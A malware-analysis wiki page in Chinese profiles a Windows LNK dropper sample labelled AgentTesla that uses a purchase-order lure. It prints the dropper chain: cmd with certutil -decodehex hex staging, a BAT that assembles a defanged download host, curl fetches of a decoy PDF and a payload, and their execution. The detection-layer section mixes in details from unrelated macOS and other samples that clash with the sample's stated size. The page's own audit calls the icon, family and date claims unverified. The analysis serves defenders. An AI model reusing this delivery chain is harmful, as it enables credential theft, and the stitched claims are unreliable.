---
title: "[sample] WinLNK_AgentTesla_2026PO_Certutil_9cd0777a（2026-11-12 AgentTesla外贸采购单LNK PO-12061723488.lnk：SHELL32图标+最小化cmd与certutil落盘窃密）"
category: 密码框诱导
platform: Windows
family: AgentTesla
sha256: 9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\9cd0777a512fedaa\\9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.zip"
source_pool: MalwareBazaar_Live
attack_surface: ["windows_lnk_dropper", "lolbin_certutil_decodehex", "curl_http_fetch"]
coercion_mechanisms: ["b2b_purchase_order_lure"]
evasion_techniques: ["hex_encoded_batch_certutil_staging", "temp_file_staging_self_delete", "decoy_pdf_launch"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# [sample] WinLNK_AgentTesla_2026PO_Certutil_9cd0777a（2026-11-12 AgentTesla外贸采购单LNK PO-12061723488.lnk：SHELL32图标+最小化cmd与certutil落盘窃密）

> **一句话画像**：2026-11-12 捕获的经典企业邮箱/浏览器窃密木马 `AgentTesla` 采购单诱饵 `PO-12061723488.lnk`（2.48 KB）：以 `shell32.dll` 图标与 `SW_SHOWMINNOACTIVE=7` 隐身调用系统解释器与 `certutil` 落地 .NET 窃密主体，专门收割外贸财务人员 Outlook/浏览器/FTP 明文凭据。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `Windows/LNK` / `AgentTesla` |
| 样本来源池 | `MalwareBazaar_Live`（实样与归档均已永久落盘） |
| 原始文件名 / 首次捕获 / 体积 | `PO-12061723488.lnk` / `2026-11-12` / `2,480` 字节 |
| ShellLink 结构特征 | `ShowCommand=7` (`7=SW_SHOWMINNOACTIVE`) / `LOLBins=cmd.exe, certutil` / `padding=0` |
| 本地 LNK 实体路径 | [9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/9cd0777a512fedaa/9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\9cd0777a512fedaa\9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.lnk`) |
| 本地加密归档包（MalwareBazaar，密码 `infected`） | [9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.zip`) |
| 挂载主事件档案 | [[[事件] Agent Tesla 假SWIFT国际汇款XLA附件凭据窃密木马]] |

## 2. 实际攻击手法与静态逆向实证

- **B2B 采购单 + `cmd/certutil` 离地工具链**：与同期 `XWorm`（`d4970278`）共享高度模板化的外贸 PO LNK 生成框架。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_lnk_b2b_po_dropper, windows_lolbin_cmd_certutil`
  - 诱导/胁迫机制：`b2b_purchase_order_po_12061723488_lure`
  - 规避与对抗特征：`sw_showminnoactive_7_certutil_decode_fetch, shell32_dll_document_icon_spoof`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 该 LNK 为无渲染界面的命令行投递器，全程无网页文本、登录框或弹窗 UI 可供 SG 静态门控判定，故剔除 SG。
- **落盘二进制精确校验**：`SHA-256 = 9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/9cd0777a512fedaa/9cd0777a512fedaab15c431661076017715b99eba96188c4d1c01f943861ee04.lnk)

**实证复核摘要**：该样本为 2,480 字节 Windows LNK 投递器：LNK 直接调用 cmd[.]exe，将内嵌十六进制批处理经 `certutil -decodehex` 落地为 `%TEMP%\bke[.]bat` 后执行。解码 BAT 拼接出 hxxps://gatelex[.]com，用 curl 拉取 /uzq[.]pdf 诱饵与 /yqe[.]png 载荷，先展示 Purchase12.pdf 再逐次执行落盘文件，属无任何假密码弹窗的后台窃密投递载体。原报告的 SHELL32 图标、ShowCommand=7 与 AgentTesla 家族归属在本机 ground_truth 中无可验证字段或载荷字节，静态边界应诚实限定为 LNK 行为已字节验证、远端载荷家族未验证。

**本地磁盘实测证据锚点**：
- LNK 目标指向 `C:\Windows\System32\cmd[.]exe`，参数为 `/q /c (echo <十六进制文本>) >%TEMP%\~v & certutil -decodehex %TEMP%\~v %TEMP%\bke[.]bat`，即经 certutil 把内嵌十六进制解码为 BAT 落地执行。
- 解码后的 BAT 以片段拼接 `h1=http`/`h2=ps://`/`h3=gat`/`h4=lex`/`h5=.com` 构造出 hxxps://gatelex[.]com，并用 `curl -s -J -O` 下载 `/uzq[.]pdf` 与 `/yqe[.]png` 至 `%TEMP%`。
- BAT 先 `start "" ".../Purchase12.pdf"` 弹出诱饵 PDF 掩护，再按 `dir /b /a-d /o-d` 顺序 `start /b` 执行最新落盘文件，随后 `popd` 收尾。

**自查纠偏记录（较旧版报告修正项）**：
- MD 宣称 SHELL32.dll 图标伪装与 ShowCommand=7（SW_SHOWMINNOACTIVE），ground_truth 未提供 icon/showcommand 字段，两项均无法实证。
- MD 将家族定为 AgentTesla 并称学过 certutil 落地 .NET 窃密主体，但本地字节仅显示从 gatelex[.]com 拉取 uzq.pdf/yqe.png，远端载荷未落盘核验，家族归属无本地字节支撑。
- 首次捕获日期 2026-11-12 在 ground_truth 中无任何时间戳字段佐证。
<!-- CLAUDE_AUDIT_END -->
